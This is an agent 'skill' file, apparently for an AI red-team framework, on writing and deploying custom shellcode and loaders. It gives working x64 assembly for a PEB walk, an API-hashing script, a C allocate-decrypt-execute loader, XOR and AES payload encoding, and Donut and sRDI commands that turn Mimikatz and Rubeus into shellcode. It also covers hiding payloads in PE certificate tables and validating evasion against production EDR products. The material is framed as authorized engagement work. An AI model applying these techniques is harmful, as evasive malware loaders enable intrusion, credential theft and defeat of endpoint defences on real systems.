---
name: offensive-shellcode
description: 'Develops and deploys custom shellcode for authorized red team engagements.
  Covers position-independent code (PIC) fundamentals, Windows PEB traversal for
  kernel32.dll base resolution and Export Address Table parsing, API hashing (ROR13,
  djb2) for import-free function resolution, the allocate-write-execute loader pattern
  (RW then VirtualProtect to RX -- never RWX), null-byte avoidance and encoding (XOR,
  AES, RC4), PE-to-shellcode conversion (Donut, sRDI, pe_to_shellcode), loader design
  in Zig/Rust/Nim with staged memory allocation (DripLoader chunked NO_ACCESS reserves),
  shellcode storage locations (PE certificate table, extra section, resource, remote
  fetch), and cross-platform considerations (ARM64 PAC, Linux eBPF arena, macOS sealed
  volumes). The honesty gate: shellcode that executes in a bare VM but triggers every
  EDR on a production endpoint is not operational -- validate against the target EDR in
  a lab before deployment. Use when writing custom shellcode, building a loader, converting
  a PE to PIC, or selecting a storage/injection technique for an engagement. Activates for
  shellcode, PIC, PEB walk, API hashing, Donut, sRDI, shellcode loader, DripLoader,
  SysWhispers, position-independent code, and allocate-write-execute.

  '
domain: cybersecurity
subdomain: exploit-development
tags:
- shellcode
- PIC
- PEB-walk
- API-hashing
- loaders
- Donut
- sRDI
- DripLoader
- ATT&CK-T1055
- ATT&CK-T1620
- ATT&CK-T1027.009
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1055
- T1620
- T1027.009
- T1027
- T1106
related_skills:
- offensive-edr-evasion
- offensive-exploit-development
- offensive-advanced-redteam
---
# Offensive: Shellcode Development & Loaders

## When to Use

Use this skill when you need to write, encode, load, or inject custom shellcode during an
authorized engagement. This covers the full lifecycle: writing position-independent assembly
that resolves its own imports, packaging it into a loader that allocates/writes/executes
without triggering EDR, converting existing PE executables into shellcode (Donut, sRDI), and
storing the payload where static analysis does not look.

Shellcode is the bridge between an exploit or delivery mechanism and your C2 implant. The
default msfvenom output will not survive a modern EDR -- custom development is the baseline
for mature-defender environments.

**Authorization:** custom shellcode is inherently dual-use. Confirm your rules of engagement
permit custom payload development and that you have a lab environment mirroring the target
EDR for pre-engagement validation.

## Prerequisites

- An assembler: NASM, MASM, or Keystone (Python bindings for rapid prototyping).
- A C/C++ or Zig/Rust/Nim compiler for loader development.
- WinDbg or x64dbg for shellcode debugging (step through PEB walk, verify API resolution).
- PE-to-shellcode tools: Donut, sRDI, pe_to_shellcode.
- A target EDR lab for validation (same product/version as the engagement target).

## The Shellcode Gate (read first -- non-negotiable)

**Shellcode that executes in a bare VM but dies to every production EDR is not operational
shellcode.** The discipline is: write, encode, load, then validate against the real EDR
before deploying on target.

**NOT a deliverable:**
- Raw msfvenom output with no encoding or custom loader -- signatured within seconds.
- A loader that allocates RWX memory (PAGE_EXECUTE_READWRITE) -- the single strongest EDR
  heuristic.
- Shellcode tested only against Windows Defender when the target runs CrowdStrike.

**IS a deliverable:**
- PIC shellcode with runtime API resolution, AES-encrypted at rest, loaded via a two-step
  RW-then-RX allocation, validated against the target EDR in a lab with no alert after a
  15-minute dwell.

## Workflow

### Step 1 -- Write position-independent assembly (PEB walk)

Resolve `kernel32.dll` base address without any imports by walking the PEB:

```nasm
; x64 -- get kernel32 base via PEB->Ldr->InMemoryOrderModuleList
xor rcx, rcx
mov rax, gs:[rcx + 0x60]       ; RAX = PEB
mov rax, [rax + 0x18]          ; RAX = PEB->Ldr
mov rsi, [rax + 0x20]          ; RSI = InMemoryOrderModuleList.Flink
lodsq                          ; skip exe entry
xchg rax, rsi
lodsq                          ; skip ntdll entry
mov rbx, [rax + 0x20]          ; RBX = kernel32 base address
```

Then parse the Export Address Table to find `GetProcAddress`, and from there resolve
`LoadLibraryA` to load any other DLL (e.g., `ws2_32.dll` for networking).

### Step 2 -- API hashing for import resolution

Use a hash function (ROR13 is the classic, djb2 is simpler) to compare export names
without embedding plaintext strings:

```python
# djb2 hash for API name resolution
def djb2(name):
    h = 5381
    for c in name.encode():
        h = ((h << 5) + h + c) & 0xFFFFFFFF
    return h

# Pre-compute hashes for the functions you need
for fn in ["GetProcAddress", "LoadLibraryA", "VirtualAlloc", "VirtualProtect"]:
    print(f"{fn}: 0x{djb2(fn):08x}")
```

In the shellcode, walk the EAT and compare each export name's hash against your
pre-computed values -- no plaintext API strings appear in the binary.

### Step 3 -- Build the loader (allocate-write-execute)

The loader manages memory allocation, decryption, and execution. Never allocate RWX.

```c
// Two-step allocation: RW for writing, then VirtualProtect to RX
SIZE_T scSize = sizeof(shellcode_buf);
LPVOID mem = VirtualAlloc(NULL, scSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

// Decrypt shellcode in place (AES or XOR)
aes_decrypt(encrypted_shellcode, key, iv, mem, scSize);

// Switch to executable
DWORD oldProtect;
VirtualProtect(mem, scSize, PAGE_EXECUTE_READ, &oldProtect);

// Execute via function pointer cast
((void(*)())mem)();
```

For DripLoader-style chunked allocation (harder to detect):
1. Reserve a 64 KB NO_ACCESS region.
2. Allocate 4 KB RW chunks within that region.
3. Write shellcode chunks in randomized order.
4. VirtualProtect the region to RX.
5. Overwrite a legitimate function prologue with a JMP trampoline.
6. All calls via direct syscalls (NtAllocateVirtualMemory, NtWriteVirtualMemory).

### Step 4 -- Encode and encrypt the payload

```python
# XOR encode shellcode (simple but effective against static signatures)
import os, struct

key = os.urandom(4)
with open("shellcode.bin", "rb") as f:
    sc = f.read()

encoded = bytes([sc[i] ^ key[i % len(key)] for i in range(len(sc))])
print(f"Key: {key.hex()}")
print(f"Encoded size: {len(encoded)}")

with open("shellcode.enc", "wb") as f:
    f.write(encoded)
```

```bash
# AES-256 encrypt with openssl for stronger protection
openssl enc -aes-256-cbc -salt -in shellcode.bin -out shellcode.aes \
  -pass pass:engagement-key-2026 -pbkdf2
```

### Step 5 -- PE-to-shellcode conversion

When you have a compiled tool (Mimikatz, Rubeus, etc.) and need it as PIC:

```bash
# Donut -- the standard PE/DLL/.NET-to-shellcode converter
git clone https://github.com/TheWover/donut && cd donut && make
./donut -i Rubeus.exe -a 2 -f 1 -o rubeus.bin   # x64, raw output

# sRDI -- DLL to shellcode with reflective loading
git clone https://github.com/monoxgas/sRDI && cd sRDI
python3 ConvertToShellcode.py -f DllMain mimikatz.dll -o mimi.bin
```

### Step 6 -- Store the payload

| Location | Detection risk | Notes |
|----------|---------------|-------|
| PE `.rsrc` section | High | Most scanned by AV |
| Extra PE section | Medium | Use second-to-last section |
| PE certificate table | Low | Keeps main signature valid; only loader DLL signature breaks |
| Hardcoded in `.text` | Medium | Requires recompile per engagement |
| Remote fetch (HTTPS) | Variable | No payload on disk; network IoC instead |

The certificate-table technique is recommended: append encrypted shellcode to the PE's
Authenticode certificate data, update the PE header's certificate-table size, and have
the loader parse its own PE headers to locate the payload at runtime.

## Loader Language Reference

| Language | Binary size | Runtime deps | Notes |
|----------|------------|--------------|-------|
| Zig | ~8 KB | None | Smallest; no runtime; cross-compile trivially |
| Rust | ~15 KB | None (no_std) | Memory-safe; good Windows API crates |
| Nim | ~30 KB | None (--gc:none) | High-level syntax; compiles to C |
| Go | ~2 MB | Go runtime | Large; runtime signatures; use only if blending with Go ecosystem |
| C/C++ | ~10 KB | MSVCRT | Full control; largest existing codebase of examples |

## Validation Gate (before reporting)

1. **What did you actually achieve?** The shellcode executed, established a C2 callback,
   and was not detected by the target EDR (name product and version). Show the beacon
   check-in timestamp and confirm no alert fired within the observation window.
2. **What does the target lose?** Shellcode execution is the enabler -- the impact comes
   from what the implant does next (credential access, lateral movement, data exfil).
   Report the chain, not just "shellcode ran."
3. **Reproducible in scope?** The exact shellcode, loader, encoding, and delivery method
   are documented. Another operator can rebuild and redeploy from these artifacts.

## Key Concepts

| Term | Definition |
|------|-----------|
| **PIC** | Position-Independent Code -- runs at any address without relocation fixups |
| **PEB walk** | Traversing the Process Environment Block to find loaded DLL base addresses without imports |
| **API hashing** | Comparing export names by hash to avoid plaintext strings in the binary |
| **RW-then-RX** | Allocating as read-write, writing payload, then switching to read-execute (never RWX) |
| **sRDI** | Shellcode Reflective DLL Injection -- converts a DLL to PIC with a reflective loader stub |
| **DripLoader** | Chunked allocation pattern: reserve NO_ACCESS, write in randomized 4 KB RW chunks, flip to RX |

## Tools & Systems

- **Keystone** -- assembler framework with Python bindings for rapid shellcode prototyping
- **Donut** -- PE/DLL/.NET to position-independent shellcode converter
- **sRDI** -- DLL to reflective shellcode converter
- **DripLoader** -- chunked-allocation loader with direct syscalls
- **SysWhispers3** -- syscall stub generator to bypass ntdll hooks in loaders
- **ScareCrow / NimPackt** -- evasive loader frameworks with multiple injection techniques
- **WinDbg / x64dbg** -- step through PEB walk and API resolution during development

## Common Pitfalls

- **Allocating RWX memory.** PAGE_EXECUTE_READWRITE is the strongest single heuristic every
  EDR checks. Always use the two-step RW-then-RX pattern.
- **Hardcoding SSNs.** System Service Numbers change between Windows builds. Resolve them
  at runtime via HalosGate or by reading clean ntdll stubs.
- **Leaving debug breakpoints (INT3) in production shellcode.** Remove all `0xCC` bytes
  before deployment.
- **Testing against the wrong EDR.** Defender is not CrowdStrike. Validate against the
  exact product and version the target runs.
- **Embedding plaintext strings.** API names, C2 URLs, and config values must be
  encrypted or hashed. Any plaintext string is a free YARA signature.

## Related Skills & Chains

- **offensive-edr-evasion** -- loaders must incorporate EDR evasion (unhooking, AMSI/ETW
  patching) or the shellcode dies on execution.
- **offensive-exploit-development** -- exploit payloads deliver shellcode as the final
  stage after gaining control of execution flow.
- **offensive-advanced-redteam** -- shellcode is packaged within the C2 framework's
  stager/beacon for the engagement.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
research by TheWover (Donut), monoxgas (sRDI), and the SpecterOps/MDSec shellcode-loading
literature.*
